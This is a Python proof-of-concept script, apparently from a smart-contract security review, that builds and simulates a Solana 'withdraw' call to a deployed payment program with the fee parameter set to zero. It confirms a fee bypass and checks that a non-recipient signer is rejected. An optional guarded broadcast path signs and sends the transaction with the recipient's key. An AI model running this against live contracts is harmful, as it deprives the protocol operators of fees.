#!/usr/bin/env python3
"""EX-334 Helio Program 1 fee-bypass demonstration / guarded withdrawal builder.

Read-only by default (dry-run uses Solana simulateTransaction with sigVerify=false and
never signs or sends). Broadcast requires BOTH --broadcast and explicit env:
  CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX334_NO_GO
  PRIVATE_KEY=<base58 secret key of the stored payment recipient>
This is a NO-GO package: only the stored recipient can sign withdraw, so an arbitrary
attacker cannot extract the fee saving. Keys are read from env and never printed.
"""
import argparse, base64, hashlib, json, os, struct, sys, time, urllib.request
from solders.pubkey import Pubkey
from solders.instruction import Instruction, AccountMeta
from solders.message import Message
from solders.transaction import VersionedTransaction
from solders.signature import Signature
from solders.hash import Hash

TOKEN = "TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA"
ATA_PROG = "ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL"
SYSTEM = "11111111111111111111111111111111"
P1 = "ENicYBBNZQ91toN7ggmTxnDGZW14uv9UkumN7XBGeYJ4"
P1_PD = "Hzfe2FnvTqSDbGDaVco4xETgSsjxD5EeUCn3e7hss8Tk"
EXPECTED_ELF_SHA256 = "702a610fd556c87e1815ac8c7147e26ecff65581448d18a6a806b952903d3863"
HELIO_FEE = "FudPMePeNqmnjMX19zEKDfGXpbp6HAdW6ZGprB5gYRTZ"
DAO_FEE = "JBGUGPmKUEHCpxGGoMowQxoV4c7HyqxEnyrznVPxftqk"
DEFAULT_PAYMENT = "EwHKf84aPb7xQzgLPq4ZXyZG8JjmBgup6yJ1MzQ5ocB3"
ATTACKER_DEMO = "9xQeWvG816bUx9EPjHmaT23yvVM2ZWbrrpZb9PusVFin"
CONFIRM = "YES_I_UNDERSTAND_EX334_NO_GO"

RPC = os.environ.get("SOLANA_RPC_URL", "https://solana-rpc.publicnode.com")

def rpc(method, params, attempts=5):
    body = json.dumps({"jsonrpc":"2.0","id":1,"method":method,"params":params}).encode()
    last = None
    for i in range(attempts):
        try:
            req = urllib.request.Request(RPC, data=body, headers={"content-type":"application/json","user-agent":"exec-campaign-readonly/1.0"})
            with urllib.request.urlopen(req, timeout=45) as r:
                d = json.load(r)
            if "error" in d: last = d
            else: return d
        except Exception as e:
            last = repr(e)
        time.sleep(1.5*(i+1))
    raise RuntimeError(f"RPC failed: {last}")

def b64(acct):
    return base64.b64decode(acct["data"][0])

def disc(name):
    return hashlib.sha256(f"global:{name}".encode()).digest()[:8]

TOKEN_PK = Pubkey.from_string(TOKEN); ATA_PK = Pubkey.from_string(ATA_PROG); SYS_PK = Pubkey.from_string(SYSTEM); P1_PK = Pubkey.from_string(P1)

def derive_ata(owner, mint):
    return Pubkey.find_program_address([bytes(owner), bytes(TOKEN_PK), bytes(mint)], ATA_PK)[0]

def load_payment(payment_addr):
    info = rpc("getAccountInfo", [payment_addr, {"encoding":"base64","commitment":"finalized"}]).get("result",{}).get("value")
    if not info: raise SystemExit(f"ABORT: payment account {payment_addr} not found")
    if info.get("owner") != P1: raise SystemExit(f"ABORT: payment account owner {info.get('owner')} != P1 {P1}")
    raw = b64(info)
    if len(raw) < 208: raise SystemExit(f"ABORT: payment account data too short ({len(raw)})")
    amount, withdrawal, start_at, end_at, interval = struct.unpack("<5Q", raw[8:48])
    d = {
      "address": payment_addr, "amount_raw": amount, "withdrawal_raw": withdrawal,
      "start_at": start_at, "end_at": end_at, "interval": interval,
      "sender": str(Pubkey.from_bytes(raw[48:80])),
      "sender_token_account": str(Pubkey.from_bytes(raw[80:112])),
      "recipient": str(Pubkey.from_bytes(raw[112:144])),
      "recipient_token_account": str(Pubkey.from_bytes(raw[144:176])),
      "mint": str(Pubkey.from_bytes(raw[176:208])),
    }
    pay = Pubkey.from_string(payment_addr)
    d["payment_token_account"] = str(derive_ata(pay, Pubkey.from_string(d["mint"])))
    d["helio_fee_token_account"] = str(derive_ata(Pubkey.from_string(HELIO_FEE), Pubkey.from_string(d["mint"])))
    d["dao_fee_token_account"] = str(derive_ata(Pubkey.from_string(DAO_FEE), Pubkey.from_string(d["mint"])))
    d["pda_signer"] = str(Pubkey.find_program_address([bytes(pay)], P1_PK)[0])
    tok = rpc("getAccountInfo", [d["payment_token_account"], {"encoding":"base64","commitment":"finalized"}]).get("result",{}).get("value")
    d["payment_token_balance_raw"] = int.from_bytes(b64(tok)[64:72], "little") if tok else 0
    return d

def preflight_program():
    pa = rpc("getAccountInfo", [P1, {"encoding":"base64","commitment":"finalized"}]).get("result",{}).get("value")
    if not pa or not pa.get("executable"): raise SystemExit("ABORT: P1 program account missing/not executable")
    pd = rpc("getAccountInfo", [P1_PD, {"encoding":"base64","commitment":"finalized"}]).get("result",{}).get("value")
    if not pd: raise SystemExit("ABORT: P1 ProgramData missing")
    raw = b64(pd)
    if len(raw) <= 45: raise SystemExit("ABORT: ProgramData too short")
    opt = raw[12]
    elf = raw[45:] if opt == 1 else raw[13:]
    sha = hashlib.sha256(elf).hexdigest()
    if sha != EXPECTED_ELF_SHA256:
        raise SystemExit(f"ABORT: P1 ELF sha256 changed: {sha} != {EXPECTED_ELF_SHA256}")
    return {"foreground_slot": rpc("getSlot", [{"commitment":"finalized"}]).get("result"), "elf_sha256": sha}

def build_withdraw_ix(d, signer_pk, base_fee):
    keys = [
        AccountMeta(signer_pk, True, True),
        AccountMeta(Pubkey.from_string(d["recipient"]), False, True),
        AccountMeta(Pubkey.from_string(d["recipient_token_account"]), False, True),
        AccountMeta(Pubkey.from_string(d["address"]), False, True),
        AccountMeta(Pubkey.from_string(d["payment_token_account"]), False, True),
        AccountMeta(Pubkey.from_string(d["helio_fee_token_account"]), False, True),
        AccountMeta(Pubkey.from_string(d["dao_fee_token_account"]), False, True),
        AccountMeta(Pubkey.from_string(HELIO_FEE), False, False),
        AccountMeta(Pubkey.from_string(DAO_FEE), False, False),
        AccountMeta(Pubkey.from_string(d["pda_signer"]), False, False),
        AccountMeta(Pubkey.from_string(d["mint"]), False, False),
        AccountMeta(TOKEN_PK, False, False),
        AccountMeta(SYS_PK, False, False),
    ]
    return Instruction(P1_PK, disc("withdraw") + struct.pack("<Q", base_fee), keys)

def simulate(d, signer_str, base_fee, fee_payer_str=None):
    signer_pk = Pubkey.from_string(signer_str)
    payer_pk = Pubkey.from_string(fee_payer_str or signer_str)
    bh = rpc("getLatestBlockhash", [{"commitment":"confirmed"}]).get("result",{}).get("value",{}).get("blockhash")
    ix = build_withdraw_ix(d, signer_pk, base_fee)
    msg = Message.new_with_blockhash([ix], payer_pk, Hash.from_string(bh))
    tx = VersionedTransaction.populate(msg, [Signature.default()] * msg.header.num_required_signatures)
    res = rpc("simulateTransaction", [base64.b64encode(bytes(tx)).decode(), {"encoding":"base64","sigVerify":False,"replaceRecentBlockhash":True,"commitment":"confirmed"}])
    v = (res.get("result") or {}).get("value") or {}
    logs = v.get("logs") or []
    return {"signer": signer_str, "base_fee": base_fee, "err": v.get("err"), "unitsConsumed": v.get("unitsConsumed"),
            "amount_logs": [l for l in logs if "Amount" in l or "fee" in l.lower() or "Error" in l], "logs_tail": logs[-8:]}

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--payment", default=os.environ.get("PAYMENT_ACCOUNT", DEFAULT_PAYMENT))
    ap.add_argument("--base-fee", type=int, default=int(os.environ.get("BASE_FEE", "0")))
    ap.add_argument("--dry-run", action="store_true", default=True)
    ap.add_argument("--broadcast", action="store_true")
    ap.add_argument("--json", action="store_true", help="print JSON result")
    args = ap.parse_args()

    prog = preflight_program()
    d = load_payment(args.payment)
    print(f"Preflight OK: P1={P1} ELF_sha256={prog['elf_sha256']} slot={prog['foreground_slot']}")
    print(f"Payment {d['address']}: amount_raw={d['amount_raw']} withdrawal_raw={d['withdrawal_raw']} expired={d['end_at'] < int(time.time())}")
    print(f"Payment token balance raw={d['payment_token_balance_raw']} recipient={d['recipient']}")
    if d["payment_token_balance_raw"] <= 0:
        raise SystemExit("ABORT: payment token account has no balance")
    if not args.broadcast:
        r0 = simulate(d, d["recipient"], args.base_fee)
        r35 = simulate(d, d["recipient"], 35)
        rneg = simulate(d, ATTACKER_DEMO, args.base_fee, fee_payer_str=d["recipient"])
        print("DRY_RUN simulate withdraw(baseFee=%d) recipient signer: err=%s logs=%s" % (args.base_fee, r0["err"], r0["amount_logs"]))
        print("CONTROL simulate withdraw(baseFee=35) recipient signer: err=%s logs=%s" % (r35["err"], r35["amount_logs"]))
        print("NEGATIVE_CONTROL non-recipient signer: err=%s logs=%s" % (rneg["err"], rneg["amount_logs"]))
        out = {"program": prog, "payment": d, "sim_base_fee_0_recipient": r0, "sim_base_fee_35_recipient": r35, "sim_attacker_signer": rneg, "recorded_unix": int(time.time())}
        if args.json: print(json.dumps(out, indent=2))
        if r0["err"] is not None: raise SystemExit("ABORT: dry-run recipient simulation failed")
        if any("fee 0" not in l for l in r0["amount_logs"]) and args.base_fee == 0:
            raise SystemExit("ABORT: expected fee 0 log not observed")
        return
    # Broadcast path (NO-GO; guarded)
    if os.environ.get("CONFIRM_BROADCAST") != CONFIRM:
        raise SystemExit(f"ABORT: set CONFIRM_BROADCAST={CONFIRM} explicitly (NO-GO demo only)")
    sk = os.environ.get("PRIVATE_KEY", "")
    if not sk:
        raise SystemExit("ABORT: PRIVATE_KEY env var (base58 secret key) required for --broadcast")
    from solders.keypair import Keypair
    kp = Keypair.from_base58_string(sk)
    signer = str(kp.pubkey())
    if signer != d["recipient"]:
        raise SystemExit(f"ABORT: signer {signer} != stored recipient {d['recipient']}; UnauthorizedSigner 6015 expected. NO-GO: attacker cannot withdraw.")
    bh = rpc("getLatestBlockhash", [{"commitment":"confirmed"}]).get("result",{}).get("value",{}).get("blockhash")
    ix = build_withdraw_ix(d, kp.pubkey(), args.base_fee)
    msg = Message.new_with_blockhash([ix], kp.pubkey(), Hash.from_string(bh))
    tx = VersionedTransaction(msg, [kp])
    sig = rpc("sendTransaction", [base64.b64encode(bytes(tx)).decode(), {"encoding":"base64","skipPreflight":False,"preflightCommitment":"confirmed"}])
    print("BROADCASTED withdraw tx signature:", sig)
    print("NO-GO context: this only succeeds for the stored recipient wallet; no permissionless extraction.")

if __name__ == "__main__":
    main()
